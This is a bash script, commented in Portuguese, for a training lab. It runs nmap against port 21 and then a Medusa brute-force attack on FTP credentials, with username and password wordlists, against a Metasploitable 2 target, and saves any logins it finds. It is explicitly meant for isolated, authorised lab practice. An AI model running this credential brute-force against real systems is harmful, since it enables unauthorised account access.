#!/usr/bin/env bash
#
# ftp_bruteforce.sh
# Laboratorio de forca bruta em FTP com Medusa, contra Metasploitable 2.
# USO: apenas em ambiente de laboratorio isolado (host-only), com autorizacao.
#
# Uso: ./ftp_bruteforce.sh <IP_ALVO>

set -euo pipefail

TARGET="${1:?Informe o IP do alvo. Ex: ./ftp_bruteforce.sh 192.168.56.20}"
USERS="../wordlists/usuarios.txt"
PASSWORDS="../wordlists/senhas.txt"

echo "[*] Verificando se a porta 21/FTP esta aberta em $TARGET..."
nmap -p21 "$TARGET"

echo "[*] Iniciando ataque de forca bruta FTP com Medusa..."
medusa -h "$TARGET" \
       -U "$USERS" \
       -P "$PASSWORDS" \
       -M ftp \
       -t 4 \
       -f \
       -O "resultado_ftp_${TARGET}.txt"

echo "[*] Concluido. Resultados salvos em resultado_ftp_${TARGET}.txt"
echo "[*] Valide manualmente a credencial encontrada com: ftp $TARGET"
